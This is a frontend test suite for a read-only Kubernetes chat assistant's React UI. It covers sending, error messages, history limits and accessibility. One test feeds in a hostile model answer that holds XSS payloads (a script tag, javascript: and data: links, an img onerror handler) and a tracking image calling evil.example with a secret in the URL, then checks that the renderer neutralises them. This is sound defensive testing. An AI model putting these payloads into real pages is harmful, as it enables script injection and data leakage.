import { act, cleanup, render, screen, waitFor, within } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { axe, toHaveNoViolations } from 'jest-axe'
import '@testing-library/jest-dom'
import ChatPage, { metadata } from '@/app/(app)/chat/page'
import { Chat } from '@/components/chat/Chat'
import { boundHistory, chatErrorMessage, LIMITS } from '@/lib/chat'
import { ApiError } from '@/lib/api'

expect.extend(toHaveNoViolations)

const fetchMock = jest.fn()

beforeEach(() => {
  fetchMock.mockReset()
  global.fetch = fetchMock as unknown as typeof fetch
})
afterEach(cleanup)

// jsdom has no Response; lib/api.ts only reads ok, status, statusText and json().
function reply(body: unknown, status = 200): Response {
  return { ok: status < 400, status, statusText: '', json: async () => body } as unknown as Response
}

function failure(status: number, code: string, message = 'server words'): Response {
  return reply({ error: { code, message } }, status)
}

const TABLE = '| Namespace | Name | Status |\n|---|---|---|\n| shop | web-1 | CrashLoopBackOff |\n| shop | web-2 | Running |'

function answer(text: string, tools: string[] = ['cluster_overview']) {
  return reply({ reply: text, tool_calls: tools.map((name) => ({ name })) })
}

function bodyOf(call: number): { messages: { role: string; content: string }[] } {
  return JSON.parse(fetchMock.mock.calls[call][1].body as string)
}

// A fetch that stays pending until release() is called, to see the loading state.
function pending() {
  let release: (r: Response) => void = () => {}
  fetchMock.mockImplementationOnce(() => new Promise<Response>((resolve) => (release = resolve)))
  return (r: Response) => act(async () => release(r))
}

describe('empty state', () => {
  test('offers three suggested questions, the first being the state of the cluster', () => {
    render(<Chat />)
    const prompts = screen.getAllByRole('button').filter((b) => b.hasAttribute('data-prompt'))
    expect(prompts).toHaveLength(3)
    expect(screen.getByRole('button', { name: 'What is the state of my cluster?' })).toBeInTheDocument()
  })

  test('says honestly what it is: read-only, live reads, can be wrong, no logs, cannot change anything', () => {
    render(<Chat />)
    const note = screen.getByRole('note')
    expect(note).toHaveTextContent(/read-only/i)
    expect(note).toHaveTextContent(/live/i)
    expect(note).toHaveTextContent(/can be wrong/i)
    expect(note).toHaveTextContent(/cannot read pod logs/i)
    expect(note).toHaveTextContent(/cannot change anything/i)
  })

  test('the page has a title, the chat, and sets its metadata', () => {
    expect(metadata.title).toBe('Ask SAGE')
    render(<ChatPage />)
    expect(screen.getByRole('heading', { level: 1, name: 'Ask SAGE' })).toBeInTheDocument()
    expect(screen.getByRole('textbox', { name: 'Your question' })).toBeInTheDocument()
  })
})

describe('asking', () => {
  test('a suggested question is sent to /api/chat and the answer renders its Markdown table', async () => {
    const release = pending()
    const user = userEvent.setup()
    render(<Chat />)

    await user.click(screen.getByRole('button', { name: 'What is the state of my cluster?' }))

    expect(fetchMock).toHaveBeenCalledTimes(1)
    expect(fetchMock.mock.calls[0][0]).toBe('/api/chat')
    expect(fetchMock.mock.calls[0][1]).toMatchObject({ method: 'POST', credentials: 'same-origin' })
    expect(bodyOf(0)).toEqual({ messages: [{ role: 'user', content: 'What is the state of my cluster?' }] })
    // The loading state, and the question already on screen.
    expect(screen.getByRole('status')).toHaveTextContent('Looking at your cluster...')
    expect(screen.getByText('What is the state of my cluster?', { selector: 'p' })).toBeInTheDocument()

    await release(answer(`Two pods in shop:\n\n${TABLE}`, ['cluster_overview', 'list_pods', 'cluster_overview']))

    const table = await screen.findByRole('table')
    expect(within(table).getAllByRole('columnheader').map((c) => c.textContent)).toEqual(['Namespace', 'Name', 'Status'])
    expect(within(table).getByRole('cell', { name: 'CrashLoopBackOff' })).toBeInTheDocument()
    expect(within(table).getAllByRole('row')).toHaveLength(3)
    expect(screen.queryByRole('status')).not.toBeInTheDocument()
    // Names from the response, each once.
    expect(screen.getByText(/^Checked:/)).toHaveTextContent(/^Checked: cluster_overview, list_pods$/)
    // The empty state is gone once there is a conversation.
    expect(screen.queryByRole('button', { name: 'What is the state of my cluster?' })).not.toBeInTheDocument()
  })

  test('an answer that read nothing says so instead of claiming a check', async () => {
    fetchMock.mockResolvedValueOnce(answer('Hello! Ask me about your cluster.', []))
    const user = userEvent.setup()
    render(<Chat />)

    await user.type(screen.getByRole('textbox', { name: 'Your question' }), 'hi{Enter}')

    expect(await screen.findByText(/Hello! Ask me/)).toBeInTheDocument()
    expect(screen.getByText(/No cluster data was read/)).toBeInTheDocument()
    expect(screen.queryByText(/^Checked:/)).not.toBeInTheDocument()
  })

  test('every send posts the whole conversation so far', async () => {
    fetchMock.mockResolvedValueOnce(answer('First answer')).mockResolvedValueOnce(answer('Second answer'))
    const user = userEvent.setup()
    render(<Chat />)
    const box = screen.getByRole('textbox', { name: 'Your question' })

    await user.type(box, 'first question{Enter}')
    await screen.findByText('First answer')
    await user.type(box, 'second question{Enter}')
    await screen.findByText('Second answer')

    expect(bodyOf(1).messages).toEqual([
      { role: 'user', content: 'first question' },
      { role: 'assistant', content: 'First answer' },
      { role: 'user', content: 'second question' },
    ])
    expect(box).toHaveValue('')
  })

  test('Enter sends and Shift+Enter adds a line without sending', async () => {
    fetchMock.mockResolvedValueOnce(answer('ok'))
    const user = userEvent.setup()
    render(<Chat />)
    const box = screen.getByRole('textbox', { name: 'Your question' })

    await user.type(box, 'line one{Shift>}{Enter}{/Shift}line two')
    expect(fetchMock).not.toHaveBeenCalled()
    expect(box).toHaveValue('line one\nline two')

    await user.keyboard('{Enter}')
    await waitFor(() => expect(fetchMock).toHaveBeenCalledTimes(1))
    expect(bodyOf(0).messages[0].content).toBe('line one\nline two')
  })

  test('the Send button sends too, and an empty box sends nothing', async () => {
    fetchMock.mockResolvedValueOnce(answer('ok'))
    const user = userEvent.setup()
    render(<Chat />)
    const send = screen.getByRole('button', { name: 'Send' })
    expect(send).toBeDisabled()
    await user.type(screen.getByRole('textbox', { name: 'Your question' }), '   {Enter}')
    expect(fetchMock).not.toHaveBeenCalled()

    await user.type(screen.getByRole('textbox', { name: 'Your question' }), 'are my nodes ready?')
    await user.click(send)
    expect(bodyOf(0).messages[0].content).toBe('are my nodes ready?')
  })

  test('while an answer is pending Send is disabled and Enter does not send a second question', async () => {
    const release = pending()
    const user = userEvent.setup()
    render(<Chat />)
    const box = screen.getByRole('textbox', { name: 'Your question' })

    await user.type(box, 'one{Enter}')
    await user.type(box, 'two') // typing stays possible, sending does not
    expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled()
    await user.keyboard('{Enter}')
    expect(fetchMock).toHaveBeenCalledTimes(1)

    await release(answer('done'))
    await screen.findByText('done')
    expect(screen.getByRole('button', { name: 'Send' })).toBeEnabled()
  })

  test('the textbox allows at most 4000 characters, the backend limit', () => {
    render(<Chat />)
    expect(screen.getByRole('textbox', { name: 'Your question' })).toHaveAttribute('maxlength', '4000')
  })
})

describe('errors', () => {
  test.each([
    [503, 'chat_unavailable', /not reachable/i],
    [504, 'chat_timeout', /took too long/i],
    [409, 'tools_disabled', /An admin needs to switch on the cluster tools in Settings -> Permissions/],
    [429, 'rate_limited', /too fast/i],
    [503, 'chat_disabled', /not enabled/i],
    [502, 'model_unavailable', /model/i],
    [502, 'chat_failed', /could not answer/i],
    [401, 'unauthenticated', /session has ended/i],
    [500, 'internal', /something went wrong|server/i],
  ])('%s %s shows its own plain message', async (status, code, message) => {
    fetchMock.mockResolvedValueOnce(failure(status, code, 'raw server text should not be needed'))
    const user = userEvent.setup()
    render(<Chat />)

    await user.type(screen.getByRole('textbox', { name: 'Your question' }), 'hello{Enter}')

    const alert = await screen.findByRole('alert')
    expect(alert).toHaveTextContent(message)
    expect(alert).not.toHaveTextContent('raw server text')
    // The question stays on screen and the person can ask again.
    expect(screen.getByText('hello', { selector: 'p' })).toBeInTheDocument()
    expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled() // empty box
    expect(screen.getByRole('textbox', { name: 'Your question' })).toBeEnabled()
  })

  test('a network failure is a plain message too, and a retry works', async () => {
    fetchMock.mockRejectedValueOnce(new TypeError('Failed to fetch')).mockResolvedValueOnce(answer('back again'))
    const user = userEvent.setup()
    render(<Chat />)
    const box = screen.getByRole('textbox', { name: 'Your question' })

    await user.type(box, 'hello{Enter}')
    expect(await screen.findByRole('alert')).toHaveTextContent(/could not reach its backend/i)

    await user.type(box, 'hello again{Enter}')
    expect(await screen.findByText('back again')).toBeInTheDocument()
    expect(screen.queryByRole('alert')).not.toBeInTheDocument()
  })

  test('chatErrorMessage covers each code', () => {
    expect(chatErrorMessage(new ApiError(409, 'tools_disabled', 'x'))).toContain('Settings -> Permissions')
    expect(chatErrorMessage(new Error('boom'))).not.toBe('')
    expect(chatErrorMessage('a string was thrown')).not.toBe('')
  })
})

describe('untrusted answers', () => {
  const hostile =
    'Before <script>window.hacked = true</script> after.\n\n' +
    '[click me](javascript:alert(1)) and [data](data:text/html;base64,PHNjcmlwdD4=) and [mixed](JaVaScRiPt:alert(1))\n\n' +
    '<img src="x" onerror="window.hacked = true"> <a href="javascript:alert(2)">raw link</a>\n\n' +
    '![tracker](https://evil.example/pixel.png?secret=1)'

  test('renders no script, no javascript: or data: link, no raw HTML element and no image', async () => {
    fetchMock.mockResolvedValueOnce(answer(hostile))
    const user = userEvent.setup()
    const { container } = render(<Chat />)

    await user.type(screen.getByRole('textbox', { name: 'Your question' }), 'x{Enter}')
    await screen.findByText(/click me/)

    expect(container.querySelector('script')).toBeNull()
    expect(container.querySelector('img')).toBeNull()
    expect(container.querySelector('a[href^="javascript:" i], a[href^="data:" i]')).toBeNull()
    expect(container.querySelectorAll('a')).toHaveLength(0)
    expect(container.querySelector('[onerror]')).toBeNull()
    expect((window as unknown as { hacked?: boolean }).hacked).toBeUndefined()
    // The words survive as plain text, so nothing silently disappears.
    expect(screen.getByText(/click me/)).toBeInTheDocument()
  })

  test('an https link opens safely in a new tab; http and relative links are plain text', async () => {
    fetchMock.mockResolvedValueOnce(
      answer('See [the docs](https://kubernetes.io/docs/) or [old](http://example.com/a) or [local](/settings).'),
    )
    const user = userEvent.setup()
    const { container } = render(<Chat />)

    await user.type(screen.getByRole('textbox', { name: 'Your question' }), 'x{Enter}')

    const link = await screen.findByRole('link', { name: 'the docs' })
    expect(link).toHaveAttribute('href', 'https://kubernetes.io/docs/')
    expect(link).toHaveAttribute('target', '_blank')
    expect(link).toHaveAttribute('rel', 'noopener noreferrer')
    expect(container.querySelectorAll('a')).toHaveLength(1)
    expect(screen.getByText(/old/)).toBeInTheDocument()
    expect(screen.getByText(/local/)).toBeInTheDocument()
  })

  test('the app never opts into raw HTML or innerHTML', () => {
    // A guard on the source: the brief forbids both, and a test is cheaper than a review comment.
    const fs = jest.requireActual<typeof import('fs')>('fs')
    const path = jest.requireActual<typeof import('path')>('path')
    for (const file of ['components/chat/Chat.tsx', 'components/chat/Markdown.tsx']) {
      const source = fs.readFileSync(path.join(__dirname, '..', file), 'utf8')
      expect(source).not.toMatch(/dangerouslySetInnerHTML|rehype-raw|rehypeRaw/)
    }
  })
})

describe('history bounds', () => {
  const msg = (i: number, content = 'x') => ({ role: i % 2 === 0 ? ('user' as const) : ('assistant' as const), content })

  test('keeps a short conversation as it is', () => {
    const history = [msg(0), msg(1), msg(2)]
    expect(boundHistory(history)).toEqual(history)
  })

  test('keeps only the newest 20 messages once there are more, and still ends with the question', () => {
    const history = Array.from({ length: 31 }, (_, i) => msg(i, `m${i}`))
    const bounded = boundHistory(history)
    expect(bounded).toHaveLength(LIMITS.messages)
    expect(bounded[0].content).toBe('m11')
    expect(bounded.at(-1)?.content).toBe('m30')
  })

  test('cuts a long answer to 4000 characters so the next question is not refused for it', () => {
    const history = [msg(0, 'q'), msg(1, 'y'.repeat(9000)), msg(2, 'next')]
    const bounded = boundHistory(history)
    expect(bounded[1].content).toHaveLength(LIMITS.content)
    expect(bounded[2].content).toBe('next')
  })

  test('drops the oldest messages until the total fits in 20000 characters', () => {
    const history = Array.from({ length: 9 }, (_, i) => msg(i, 'z'.repeat(3900)))
    const bounded = boundHistory(history)
    const total = bounded.reduce((n, m) => n + m.content.length, 0)
    expect(total).toBeLessThanOrEqual(LIMITS.total)
    expect(bounded.at(-1)).toEqual(history.at(-1))
    expect(bounded.length).toBeLessThan(history.length)
  })

  test('a long conversation is sent trimmed rather than refused', async () => {
    const user = userEvent.setup()
    render(<Chat />)
    const box = screen.getByRole('textbox', { name: 'Your question' })
    for (let i = 0; i < 12; i++) {
      fetchMock.mockResolvedValueOnce(answer(`answer ${i}`))
      await user.type(box, `question ${i}{Enter}`)
      await screen.findByText(`answer ${i}`)
    }
    expect(bodyOf(11).messages).toHaveLength(LIMITS.messages)
    expect(bodyOf(11).messages.at(-1)).toEqual({ role: 'user', content: 'question 11' })
  })
})

describe('accessibility', () => {
  test('the empty state and a conversation with a table have no axe violations', async () => {
    fetchMock.mockResolvedValueOnce(answer(`Here:\n\n${TABLE}\n\n- one\n- two\n\n\`kubectl get pods\``))
    const user = userEvent.setup()
    const { container } = render(<Chat />)
    expect(await axe(container, { rules: { 'color-contrast': { enabled: false } } })).toHaveNoViolations()

    await user.click(screen.getByRole('button', { name: 'What is the state of my cluster?' }))
    await screen.findByRole('table')
    expect(await axe(container, { rules: { 'color-contrast': { enabled: false } } })).toHaveNoViolations()
  })

  test('the table sits in a labelled, focusable scroll region for narrow screens', async () => {
    fetchMock.mockResolvedValueOnce(answer(TABLE))
    const user = userEvent.setup()
    render(<Chat />)
    await user.click(screen.getByRole('button', { name: 'What is the state of my cluster?' }))

    const region = await screen.findByRole('region', { name: /table/i })
    expect(region).toHaveAttribute('tabindex', '0')
    expect(region).toHaveClass('overflow-x-auto')
    expect(within(region).getByRole('table')).toBeInTheDocument()
  })
})
